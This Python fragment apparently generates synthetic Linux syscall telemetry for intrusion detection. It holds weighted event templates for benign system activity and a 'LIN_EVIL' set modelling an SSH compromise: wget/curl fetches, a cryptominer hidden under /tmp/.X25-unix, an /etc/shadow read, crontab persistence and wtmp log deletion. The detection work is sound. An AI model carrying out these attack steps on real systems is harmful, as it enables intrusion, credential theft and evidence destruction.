    LinTpl("accept4", "sshd", "systemd", "[{{'name': 'sockfd', 'type': 'int', 'value': 3}}]", None, "pos", w=0.3),
    LinTpl("execve", "cron", "cron", _EXEC, "/usr/sbin/cron", "zero", w=0.5),
    LinTpl("execve", "sh", "cron", _EXEC, "/bin/sh", "zero", w=0.5),
    LinTpl("clone", "cron", "systemd", None, None, "pos", w=0.6),
    LinTpl("openat", "bash", "sshd", _PATH, "{user_path}", "pos", uid="user", w=1.2),
    LinTpl("execve", "ps", "bash", _EXEC, "/bin/ps", "zero", uid="user", w=0.4),
    LinTpl("execve", "ls", "bash", _EXEC, "/bin/ls", "zero", uid="user", w=0.5),
    LinTpl("getdents64", "ls", "bash", _FD, None, "pos", uid="user", w=0.6),
    LinTpl("openat", "python3", "bash", _PATH, "/usr/lib/python3.8/{pymod}.py", "pos", uid="user", w=0.8),
    LinTpl(
        "openat", "containerd", "systemd", _PATH, "/run/containerd/io.containerd.runtime.v2.task/{hex}", "pos", w=1.5
    ),
    LinTpl("openat", "dockerd", "systemd", _PATH, "/var/lib/docker/containers/{hex}/config.v2.json", "pos", w=1),
    LinTpl("close", "dockerd", "systemd", _FD, w=1),
    LinTpl("openat", "rsyslogd", "systemd", _PATH, "/var/log/syslog", "pos", w=1),
    LinTpl(
        "cap_capable",
        "systemd-logind",
        "systemd",
        "[{{'name': 'cap', 'type': 'int', 'value': {n2}}}]",
        None,
        "zero",
        w=0.6,
    ),
    LinTpl("security_file_open", "snapd", "systemd", _PATH, "/snap/core/{n5}/meta/snap.yaml", "zero", w=0.6),
    LinTpl("sched_process_exit", "ps", "bash", None, None, "zero", uid="user", w=0.4),
    LinTpl("execve", "apt-get", "sh", _EXEC, "/usr/bin/apt-get", "zero", w=0.08, sus=True),
    LinTpl("execve", "unattended-upgr", "sh", _EXEC, "/usr/bin/unattended-upgrade", "zero", w=0.06, sus=True),
    LinTpl("openat", "apt-get", "sh", _PATH, "/var/lib/apt/lists/{hex}", "pos", w=0.1, sus=True),
    LinTpl("kill", "systemd", "systemd", "[{{'name': 'pid', 'type': 'int', 'value': {n4}}}]", None, "zero", w=0.3),
    LinTpl("openat", "bash", "sshd", _PATH, "/etc/passwd", "pos", uid="user", w=0.15),
    LinTpl("connect", "sshd", "systemd", _CONNECT, "{int_ip}:22", "zero", w=0.2),
)

LIN_EVIL: tuple[LinTpl, ...] = (
    LinTpl("accept4", "sshd", "systemd", "[{{'name': 'sockfd', 'type': 'int', 'value': 3}}]", None, "pos", w=1),
    LinTpl("execve", "bash", "sshd", _EXEC, "/bin/bash", "zero", w=1.2),
    LinTpl("openat", "bash", "sshd", _PATH, "{user_path}", "pos", w=3),
    LinTpl("close", "bash", "sshd", _FD, w=2.5),
    LinTpl("execve", "wget", "bash", _EXEC, "/usr/bin/wget", "zero", w=1),
    LinTpl("connect", "wget", "bash", _CONNECT, "{ext_ip}:80", "zero", w=1),
    LinTpl("execve", "curl", "bash", _EXEC, "/usr/bin/curl", "zero", w=0.6),
    LinTpl("execve", "chmod", "bash", _EXEC, "/bin/chmod", "zero", w=0.8),
    LinTpl("openat", "{miner}", "bash", _PATH, "/tmp/.X25-unix/.rsync/c/{hex}", "pos", w=2),
    LinTpl("connect", "{miner}", "bash", _CONNECT, "{ext_ip}:{pool_port}", "neg", w=2),
    LinTpl("execve", "{miner}", "bash", _EXEC, "/tmp/.X25-unix/.rsync/c/{miner}", "zero", w=0.8),
    LinTpl("security_file_open", "bash", "sshd", _PATH, "/etc/shadow", "zero", w=0.4),
    LinTpl("execve", "crontab", "bash", _EXEC, "/usr/bin/crontab", "zero", w=0.4),
    LinTpl("security_inode_unlink", "bash", "sshd", _PATH, "/var/log/wtmp", "zero", w=0.3),
    LinTpl("kill", "bash", "sshd", "[{{'name': 'pid', 'type': 'int', 'value': {n4}}}]", None, "neg", w=0.4),
    LinTpl("openat", "python3", "bash", _PATH, "/usr/lib/python3.8/{pymod}.py", "pos", w=0.6),
    LinTpl("execve", "ps", "bash", _EXEC, "/bin/ps", "zero", w=0.5),
)

LIN_EVENT_IDS: dict[str, int] = {
    "close": 3,
    "openat": 257,
    "execve": 59,
    "clone": 56,
    "socket": 41,
    "connect": 42,
    "accept4": 288,
    "getdents64": 217,
    "kill": 62,
    "cap_capable": 1003,
    "security_file_open": 1005,
    "security_inode_unlink": 1006,
    "sched_process_exit": 1004,
}
